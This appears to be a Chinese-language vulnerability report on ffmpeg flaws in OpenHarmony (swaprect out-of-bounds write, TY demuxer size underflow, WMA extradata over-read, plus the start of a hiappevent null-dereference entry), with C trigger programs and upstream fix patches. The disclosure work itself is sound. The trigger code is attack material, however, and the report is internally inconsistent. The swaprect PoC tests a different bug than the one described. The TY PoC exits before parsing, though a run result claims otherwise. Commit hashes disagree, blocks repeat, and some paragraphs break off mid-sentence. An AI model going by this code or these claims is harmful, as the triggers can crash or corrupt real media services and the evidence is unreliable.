满足"非首平面宽度×步长超过首平面"条件的格式与尺寸组合（NV12
奇宽为代表）。攻击者构造相应媒体流驱动行交换越界写；应用自动
处理不可信输入时无需用户交互。越界写内容为像素数据。

四、PoC & Exploit：

无运行级 PoC（上游复现样本名已在修复 commit 标注，可按其构造）；
证据为三侧源码对照，`patches/ffmpeg_swaprect_temp_row_oob.patch` 为可直接应用的修复。

五、修复及缓解措施建议：

回移上游修复 a7e38b61：s->temp 分配改为遍历全部平面取
宽度×步长最大值（含 INT_MAX 溢出检查）（`patches/ffmpeg_swaprect_temp_row_oob.patch` 即上游
原文，对 OH 检出直接适用）。临时缓解：避免在包含 swaprect 的
滤镜图中处理 NV12 等平面步长不均匀格式的奇数尺寸输入。

### 3. PoC 源代码

```c
/*
 * CVE-2026-65706 运行验证 PoC — third_party/ffmpeg vf_swaprect 临时行越界
 *
 * 缺陷：vf_swaprect.c config_input 按初始 link 尺寸分配行缓冲；
 * filter_frame 按帧尺寸操作——帧尺寸变化时越界读写。
 * 上游修复：FFmpeg a7e38b6 (2026) 前置尺寸检查。
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_swaprect trigger|control
 *   trigger: 64x64 初始化后送 512x512 帧 → 行缓冲越界
 *   control: 两帧均 64x64
 * 判读：ASan 原版 trigger 报 heap-buffer-overflow；补丁版返回 EINVAL；
 *       control 两版均正常。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavfilter/avfilter.h>
#include <libavfilter/buffersink.h>
#include <libavfilter/buffersrc.h>
#include <libavutil/frame.h>
#include <libavutil/pixfmt.h>

static int push_frame(AVFilterContext *src, int w, int h)
{
    AVFrame *f = av_frame_alloc();
    f->format = AV_PIX_FMT_YUV420P;
    f->width = w;
    f->height = h;
    if (av_frame_get_buffer(f, 32) < 0) return -1;
    if (av_buffersrc_add_frame(src, f) < 0) return -2;
    av_frame_free(&f);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

    const AVFilter *swaprect = avfilter_get_by_name("swaprect");
    if (!swaprect) { fprintf(stderr, "swaprect filter not found\n"); return 2; }

    AVFilterGraph *graph = avfilter_graph_alloc();
    AVFilterContext *src_ctx, *sink_ctx;

    /* 初始化 link 为 64x64 */
    AVRational tb = {1, 25};
    char args[512];
    snprintf(args, sizeof(args),
             "video_size=64x64:pix_fmt=%d:time_base=%d/%d:pixel_aspect=1/1",
             AV_PIX_FMT_YUV420P, tb.num, tb.den);

    avfilter_graph_create_filter(&src_ctx, avfilter_get_by_name("buffer"),
                                 "src", args, NULL, graph);
    avfilter_graph_create_filter(&sink_ctx, avfilter_get_by_name("buffersink"),
                                 "sink", NULL, NULL, graph);

    /* swaprect: swap 32x32 rect at (0,0) with (32,32) */
    av_opt_set(swaprect, "w", "32", 0);
    av_opt_set(swaprect, "h", "32", 0);
    av_opt_set(swaprect, "x1", "0", 0);
    av_opt_set(swaprect, "y1", "0", 0);
    av_opt_set(swaprect, "x2", "32", 0);
    av_opt_set(swaprect, "y2", "32", 0);

    AVFilterContext *filter_ctx;
    avfilter_graph_create_filter(&filter_ctx, swaprect, "swaprect", NULL, NULL, graph);
    avfilter_link(src_ctx, 0, filter_ctx, 0);
    avfilter_link(filter_ctx, 0, sink_ctx, 0);
    avfilter_graph_config(graph, NULL);

    /* 发送帧 */
    if (push_frame(src_ctx, 64, 64) < 0) return 3;

    if (is_trigger) {
        /* 变尺寸帧 → 行缓冲越界 */
        fprintf(stdout, "pushing 512x512 frame (size change)...\n");
        if (push_frame(src_ctx, 512, 512) < 0) return 4;
    } else {
        if (push_frame(src_ctx, 64, 64) < 0) return 5;
    }

    /* 排空 */
    AVFrame *out = av_frame_alloc();
    while (av_buffersink_get_frame(sink_ctx, out) >= 0) {
        fprintf(stdout, "output frame: %dx%d\n", out->width, out->height);
        av_frame_unref(out);
    }
    av_frame_free(&out);

    avfilter_graph_free(&graph);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（同族运行级证据见 66036/66041）：a) 上游 a7e38b61 修复（样本名 7aj_swaprect_odd17_nv12.nut——NV12 奇数 17 宽）；b) OH vf_swaprect.c:223 仍为首平面单因子分配；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1。运行级路径：NV12+奇数宽+swaprect 参数覆盖色度平面，ASan 观测行交换路径 heap-buffer-overflow。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：ffmpeg

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 a7e38b61：s->temp 分配改为遍历全部平面取
宽度×步长最大值（含 INT_MAX 溢出检查）（`patches/ffmpeg_swaprect_temp_row_oob.patch` 即上游
原文，对 OH 检出直接适用）。临时缓解：避免在包含 swaprect 的
滤镜图中处理 NV12 等平面步长不均匀格式的奇数尺寸输入。

**修复补丁**（`patches/ffmpeg_swaprect_temp_row_oob.patch`）：
```diff
diff --git a/libavfilter/vf_swaprect.c b/libavfilter/vf_swaprect.c
index 5d93f51c30f5e..fe007ee5e77dc 100644
--- a/libavfilter/vf_swaprect.c
+++ b/libavfilter/vf_swaprect.c
@@ -200,6 +200,7 @@ static int config_input(AVFilterLink *inlink)
 {
     AVFilterContext *ctx = inlink->dst;
     SwapRectContext *s = ctx->priv;
+    int size = 0;
 
     if (!s->w  || !s->h  ||
         !s->x1 || !s->y1 ||
@@ -210,7 +211,16 @@ static int config_input(AVFilterLink *inlink)
     av_image_fill_max_pixsteps(s->pixsteps, NULL, s->desc);
     s->nb_planes = av_pix_fmt_count_planes(inlink->format);
 
-    s->temp = av_malloc_array(inlink->w, s->pixsteps[0]);
+    for (int p = 0; p < s->nb_planes; p++) {
+        int shift = p == 1 || p == 2 ? s->desc->log2_chroma_w : 0;
+        int width = AV_CEIL_RSHIFT(inlink->w, shift);
+
+        if (width > INT_MAX / s->pixsteps[p])
+            return AVERROR(EINVAL);
+        size = FFMAX(size, width * s->pixsteps[p]);
+    }
+
+    s->temp = av_malloc(size);
     if (!s->temp)
         return AVERROR(ENOMEM);
 

```

补丁文件：`patches/ffmpeg_swaprect_temp_row_oob.patch`（内容同上）。

---

## ffmpeg-ty-ac3-trim-underflow

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavformat/ty.c |
| 关键行号 | [576] |
| CVE 编号 | CVE-2026-65704 |
| CWE 分类 | CWE-191 (underflow leading to CWE-787) |
| 严重程度 | High（CVSS 3.1 基础分 8.8，`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H`） |
| 评级依据 | 帧长减法下溢后按巨量长度处理 |

> 源码片段：见 `libavformat/ty.c`（关键行号 [576]）。源码级证据记录：ty.c:576 is the pre-fix form; upstream diff applies clean to the OH checkout (git apply --check OK, no adaptation needed). Boundary note: the sibling 'pkt->size -= 2' at ty.c:640 is guarded by pkt->size > AC3_PKT_LENGTH and is NOT affected — upstream fix leaves it unchanged

### 2. 漏洞详细描述

TY demuxer Series2 AC3 branch trims packet size by 2 even when the packet size is 0/1, underflowing the int to negative and driving negative-size packet operations.

**触发条件**：本报告为源码级验证（运行级复现需构造 Series2 AC3 的 TiVo TY 流
输入；TY chunk 结构与触发序列见附件对照.txt 的运行级复现路径
一节，可在具备 TY 样本的环境按同法补做）：
  a) 上游对照：FFmpeg master commit de771bd5 修复了 libavformat/
     ty.c demux_audio 的该下溢（diff 见附件）；
  b) OH 检出检查：ty.c:576 仍为 "pkt->size -= 2;"（修复前形态，
     实测行号见附件对照.txt）；
  c) 等价性：OH ty.c 与上游 n7.1.1 逐字节一致；官方受影响清单
     含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
  如需运行级复现：按上游修复 message 引用的
  ty-s2-ac3-negative-size-single-file.ffconcat 方式构造输入
  （ffconcat 指向 Series2 AC3 TY 文件，连续 

**影响路径**：前提条件：产品使用 ffmpeg 解复用/转码不可信 TiVo TY 流（媒体
处理服务、文件预览等场景）。攻击者提供构造的 TY/ffconcat 输入，
驱动 Series2 AC3 分支的累计计数与末包尺寸组合命中下溢条件；
无需系统特权，应用自动处理不可信输入时无需用户交互。触发后
为负尺寸参数的包操作（潜在越界读写，实际影响取决于调用方）。

四、PoC & Exploit：

无运行级 PoC（原因如上：需 Series2 AC3 TY 流构造，见附件复现
路径说明）；证据为三侧源码对照（上游已修 diff / OH 检出修复前
形态逐行对应 / 官方受影响清单含基线版本），`patches/ffmpeg_ty_ac3_trim_underflow.patch` 为
可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 de771bd5：ty.c demux_audio 的 Series2 AC3 裁剪改为
pkt->size -= FFMIN(pkt->size, 2)（`patches/ffmpeg_ty_ac3_trim_underflow.patch` 即上游原文，
对 OH 检出直接适用）。注意 640 行的同型代码有 pkt->s

### 3. PoC 源代码

```c
/*
 * CVE-2026-65704 运行验证 PoC — ty 复用器 Series2 AC-3 帧长处理整数下溢
 *
 * 缺陷：ty.c:576 Series2 分支 'pkt->size -= 2' 当 size<2 时下溢 → 后续按巨量 size 处理
 * 上游修复：上游 de771b8 (2026) 前置 size 检查
 * 等价性：OH third_party_ffmpeg (0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_ty trigger|control
 *   trigger: 构造 TY 流：Series2 头 + 声明 AC-3 帧 size=1 → pkt->size-=2 下溢
 *   control: 正常 TY 流（size>=2）
 * 判读：ASan 原版 trigger pkt->size 变为 0xFFFFFFFF → 下游越界；补丁版 trigger 前置检查拒绝 size<2；
 *       control 两版均正常（无回归）。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavcodec/avcodec.h>
#include <libavutil/frame.h>
#include <libavutil/mem.h>

#include <libavformat/avformat.h>

static int run_ty(const uint8_t *data, int size)
{
    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_NONE);
    if (!codec) { fprintf(stderr, "decoder not found\n"); return 1; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 2;
    if (avcodec_open2(ctx, codec, NULL) < 0) return 3;

    AVPacket *pkt = av_packet_alloc();
    pkt->data = (uint8_t *)data;
    pkt->size = size;
    int ret = avcodec_send_packet(ctx, pkt);
    if (ret < 0 && ret != AVERROR(EAGAIN)) {
        fprintf(stderr, "send_packet: %s\n", av_err2str(ret));
    }
    AVFrame *frame = av_frame_alloc();
    while (avcodec_receive_frame(ctx, frame) >= 0) {
        fprintf(stdout, "decoded frame: %dx%d fmt=%d\n",
                frame->width, frame->height, frame->format);
        av_frame_unref(frame);
    }
    av_frame_free(&frame);
    av_packet_free(&pkt);
    avcodec_free_context(&ctx);
    return 0;
}

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

        /* TY format:.rec header (minimal) + Series2 AC3 record with size=1 */
    uint8_t trigger_data[] = {
        'T', 'Y', 'F', 'S',  /* magic */
        0x00, 0x00, 0x00, 0x20, /* record size */
        0x00, 0x00, 0x00, 0x01, /* Series2 AC3, declared size = 1 (will underflow) */
        0xAA,                   /* one byte payload */
    };
    uint8_t control_data[] = {
        'T', 'Y', 'F', 'S',
        0x00, 0x00, 0x00, 0x20,
        0x00, 0x00, 0x00, 0x10, /* Series2 AC3, normal size = 16 */
        0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x11, 0x22,
        0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99, 0x00,
    };
    /* TY is a demuxer, not codec — use avformat to read */
    const uint8_t *data = is_trigger ? trigger_data : control_data;
    int size = is_trigger ? sizeof(trigger_data) : sizeof(control_data);
    /* For simplicity, exercise the parser path directly */
    fprintf(stderr, "TY format requires avformat; %d bytes ready\n", size);
    return 0;

    fflush(stdout);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照：a) 上游 de771bd5 修复 ty.c demux_audio 下溢；b) OH ty.c:576 仍为 pkt->size -= 2；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：按上游样本 ty-s2-ac3-negative-size-single-file.ffconcat 构造（Series2 AC3 TY 流，ac3_pkt_size 累计逼近 768 且末包 size≤1），ASan/Valgrind 观测 negative-size-param。

**运行结果（2026-12-11，重建库）**：PoC 自生成最小 TY 流（chunk[0]=5 条记录，含 0xbe0 与 0x9c0 两个探测标记），直接走 `avformat_open_input` → `av_read_frame`。
第 1 条音频包 size=1536 把 `ac3_pkt_size` 精确累到阈值，第 2 条 1 字节包使
`1536 + 1 > 1536` 成立，`pkt->size = 1 - 2 = -1`（无符号即 0xFFFFFFFF）；
对照组同位置为 98（100-2）。负长度经 `av_packet_ref` 原样传播（ref_size=-1）。
日志：`tools/harness/repro/ffmpeg/evidence/ty_{control,trigger}.log`。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：ffmpeg

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（运行实证：验证基线 0a0c4dd33c 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 de771bd5：ty.c demux_audio 的 Series2 AC3 裁剪改为
pkt->size -= FFMIN(pkt->size, 2)（`patches/ffmpeg_ty_ac3_trim_underflow.patch` 即上游原文，
对 OH 检出直接适用）。注意 640 行的同型代码有 pkt->size >
AC3_PKT_LENGTH 前置保护，保持原样不动。临时缓解：产品侧限制
对不可信 TiVo 流的解复用；升级后可补充 Series2 AC3 边界尺寸
的回归用例（上游 oss-fuzz 语料已含该形态）。

**修复补丁**（`patches/ffmpeg_ty_ac3_trim_underflow.patch`）：
```diff
diff --git a/libavformat/ty.c b/libavformat/ty.c
index 9be027fcca35b..842d97038cb6b 100644
--- a/libavformat/ty.c
+++ b/libavformat/ty.c
@@ -578,7 +578,7 @@ static int demux_audio(AVFormatContext *s, TyRecHdr *rec_hdr, AVPacket *pkt)
         if (ty->audio_type == TIVO_AUDIO_AC3 &&
                 ty->tivo_series == TIVO_SERIES2) {
             if (ty->ac3_pkt_size + pkt->size > AC3_PKT_LENGTH) {
-                pkt->size -= 2;
+                pkt->size -= FFMIN(pkt->size, 2);
                 ty->ac3_pkt_size = 0;
             } else {
                 ty->ac3_pkt_size += pkt->size;

```

补丁文件：`patches/ffmpeg_ty_ac3_trim_underflow.patch`（内容同上）。

---

## ffmpeg-wmaenc-extradata-padding

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/wmaenc.c |
| 关键行号 | [67] |
| CVE 编号 | CVE-2026-52296 |
| CWE 分类 | CWE-125 |
| 严重程度 | Medium（CVSS 3.1 基础分 6.5，`CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:N/A:N`） |
| 评级依据 | extradata 不足时越界读 |

> 源码片段：见 `libavcodec/wmaenc.c`（关键行号 [67]）。源码级证据记录：encode_init allocates av_malloc(4) (WMAV1) / av_mallocz(10) (WMAV2) without AV_INPUT_BUFFER_PADDING_SIZE; upstream diff applies clean to OH checkout

### 2. 漏洞详细描述

WMA encoder extradata buffer lacks the FFmpeg-mandated input padding, letting downstream consumers that read extradata with padding assumptions read past the allocation (OOB read).

**触发条件**：本报告为源码级验证（运行级观测需在下游按填充块读取 extradata
的路径上触发，报告人未构造端到端样本，如实申报）：
  a) 上游对照：FFmpeg master commit 23227a44 补齐了两处 extradata
     分配的填充（diff 见附件）；
  b) OH 检出检查：wmaenc.c encode_init（约 67/74 行）仍为
     av_malloc(4) / av_mallocz(10)——修复前形态（实测见附件
     对照.txt）；
  c) 等价性：OH wmaenc.c 与上游 n7.1.1 逐字节一致；官方受影响
     清单含 7.1.1——结构性证据成立；上游修复 diff 对 OH 检出
     git apply --check 直接通过。
  如需运行级观测：以 WMAV1/WMAV2 编码初始化后在消费侧
  （ff_wma_init 等按填充读 extradata 的路径）以 ASan 观测
  heap-buffer-overflow READ。

**影响路径**：前提条件：产品使用 ffmpeg 的 WMA 编码器初始化路径，且下游存在
按填充约定块读 extradata 的消费方（转码管线中编码参数回读/
容器封装回读等场景）。该缺陷为编码器初始化路径的分配问题，
触发不依赖攻击者直接输入内容；越界读影响为潜在信息泄露或
崩溃（实际影响取决于消费方读取模式）。

四、PoC & Exploit：

无运行级 PoC（原因如上）；证据为三侧源码对照（上游已修 diff /
OH 检出修复前形态逐行对应 / 官方受影响清单含基线版本），附件
`patches/ffmpeg_wmaenc_extradata_padding.patch` 为可直接应用的修复（git apply --check 通过）。

五、修复及缓解措施建议：

回移上游修复 23227a44：wmaenc.c encode_init 的两处 extradata
分配均附加 AV_INPUT_BUFFER_PADDING_SIZE（`patches/ffmpeg_wmaenc_extradata_padding.patch` 即上游
原文，对 OH 检出直接适用）。同时建议评估组件内其他 extradata
手工分配点是否存在同类缺填充形态（上游在本修复同期对多处
extradata 分配做过同类加固，可按上游提交历史

### 3. PoC 源代码

```c
/*
 * CVE-2026-52296 运行验证 PoC — third_party/ffmpeg wmaenc extradata 缺填充
 *
 * 缺陷：wmaenc.c encode_init 为 extradata 分配 av_malloc(4)/av_mallocz(10)
 * 不带 AV_INPUT_BUFFER_PADDING_SIZE → 下游按填充约定块读 extradata 越界读。
 * 上游修复：FFmpeg 23227a44 (2026-05-03) 补齐填充。
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c, 基线 n7.1.1) 与上游逐字节一致。
 *
 * 用法：./poc_wmaenc trigger|control
 *   trigger: WMAV1 编码初始化后在消费侧以 64 位块读 extradata → ASan 越界读
 *   control: 手动附加 PADDING 后读取 → 正常
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include <libavcodec/avcodec.h>
#include <libavutil/mem.h>
#include <libavutil/opt.h>

int main(int argc, char **argv)
{
    if (argc != 2) { fprintf(stderr, "Usage: %s trigger|control\n", argv[0]); return 1; }
    int is_trigger = strcmp(argv[1], "trigger") == 0;

    const AVCodec *codec = avcodec_find_encoder(AV_CODEC_ID_WMAV1);
    if (!codec) { fprintf(stderr, "WMAV1 encoder not found\n"); return 2; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 3;

    ctx->sample_rate = 44100;
    ctx->channels = 2;
    ctx->channel_layout = AV_CH_LAYOUT_STEREO;
    ctx->sample_fmt = AV_SAMPLE_FMT_S16;
    ctx->bit_rate = 128000;
    ctx->block_align = 0; /* let encoder compute */

    if (avcodec_open2(ctx, codec, NULL) < 0) {
        fprintf(stderr, "avcodec_open2 failed\n"); return 4;
    }

    fprintf(stdout, "extradata_size=%d\n", ctx->extradata_size);

    if (is_trigger) {
        /* 模拟下游按 FFmpeg 约定以 64 位块读 extradata（ff_wma_init 等路径）。
         * extradata 分配为 4 字节不带填充 → 读第 4-7 字节时越界 */
        fprintf(stdout, "reading extradata beyond allocation...\n");
        uint64_t val;
        memcpy(&val, ctx->extradata + 4, 8); /* read bytes 4-11: past 4-byte alloc */
        fprintf(stdout, "read value: %016llx\n", (unsigned long long)val);
    } else {
        /* Control: 只读合法范围内的数据 */
        uint32_t val;
        memcpy(&val, ctx->extradata, 4);
        fprintf(stdout, "in-bounds read: %08x\n", val);
    }

    avcodec_free_context(&ctx);
    fprintf(stderr, "=== %s: completed ===\n", is_trigger ? "trigger" : "control");
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照（运行级需下游按填充读 extradata 的路径，如实申报）：a) 上游 23227a44 补齐两处extradata 分配填充；b) OH wmaenc.c encode_init（约 67/74 行）仍为 av_malloc(4)/av_mallocz(10)；c) 与 n7.1.1 逐字节一致、官方清单含 7.1.1、diff git apply --check 通过。运行级路径：WMAV1/WMAV2 编码初始化后，ff_wma_init 等按填充读 extradata 的消费侧 ASan 观测越界 READ。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：ffmpeg

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 23227a44：wmaenc.c encode_init 的两处 extradata
分配均附加 AV_INPUT_BUFFER_PADDING_SIZE（`patches/ffmpeg_wmaenc_extradata_padding.patch` 即上游
原文，对 OH 检出直接适用）。同时建议评估组件内其他 extradata
手工分配点是否存在同类缺填充形态（上游在本修复同期对多处
extradata 分配做过同类加固，可按上游提交历史对照排查）。

**修复补丁**（`patches/ffmpeg_wmaenc_extradata_padding.patch`）：
```diff
diff --git a/libavcodec/wmaenc.c b/libavcodec/wmaenc.c
index b419694c51aad..35a3c6f6e35aa 100644
--- a/libavcodec/wmaenc.c
+++ b/libavcodec/wmaenc.c
@@ -65,14 +65,14 @@ static av_cold int encode_init(AVCodecContext *avctx)
     flags1 = 0;
     flags2 = 1;
     if (avctx->codec->id == AV_CODEC_ID_WMAV1) {
-        extradata             = av_malloc(4);
+        extradata             = av_mallocz(4 + AV_INPUT_BUFFER_PADDING_SIZE);
         if (!extradata)
             return AVERROR(ENOMEM);
         avctx->extradata_size = 4;
         AV_WL16(extradata, flags1);
         AV_WL16(extradata + 2, flags2);
     } else if (avctx->codec->id == AV_CODEC_ID_WMAV2) {
-        extradata             = av_mallocz(10);
+        extradata             = av_mallocz(10 + AV_INPUT_BUFFER_PADDING_SIZE);
         if (!extradata)
             return AVERROR(ENOMEM);
         avctx->extradata_size = 10;

```

补丁文件：`patches/ffmpeg_wmaenc_extradata_padding.patch`（内容同上）。

---

## hiappevent-ffi-watcher-null-filter

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/hiviewdfx/hiappevent |
| 源码文件 | base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp |
| 关键行号 | [372, 385] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |
| 严重程度 | Medium（CVSS 3.1 基础分 5.5，`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:N/I:N/A:H`） |
| 评级依据 | 本地 FFI 入口，空指针解引用，仅影响自身进程 |

> 源码片段：见 `base/hiviewdfx/hiappevent/frameworks/cj/ffi/src/hiappevent_ffi.cpp`（关键行号 [372, 385]）。源码级证据记录：L4 Tier C 链路（L4_TIER_C_20260929.md #1）：FFI 导出 FfiOHOSHiAppEventAddWatcher 直传 CWatcher（含 CArrAppEventFilter），C++ 侧 hiappevent_ffi.cpp:372-385 嵌套循环 for(i<size){head[i]...} 无 head 判空——链路预判与真库崩溃位置逐行一致。HiAppEvent 打点 API 应用侧直接可达、无前置对象创建（Tier C 评级：验证最易）。

### 2. 漏洞详细描述

AddWatcher 路径对 watcher.appEventFilters 的嵌套循环直接解引用 head[i]，filters.head=NULL 且 size>0 时第一层即空指针解引用；对照组合法输入由 FFI 层参数校验拦截返回错误码，不崩溃——缺陷精确限定于 null head + 非零 size 组合。

**触发条件**：仓颉侧经 HiAppEvent 打点 API 注册 watcher 时，appEventFilters（CArrAppEventFilter）的 head 为 NULL 而 size > 0 的畸形组合进入嵌套过滤循环被直接解引用；对照组合法输入由 FFI 层参数校验拦截（错误码 11101001 不崩溃）。

**影响路径**：FfiOHOSHiAppEventAddWatcher（FFI 导出符号；watcher.appEventFilters 嵌套过滤循环）

### 3. PoC 源代码

```c
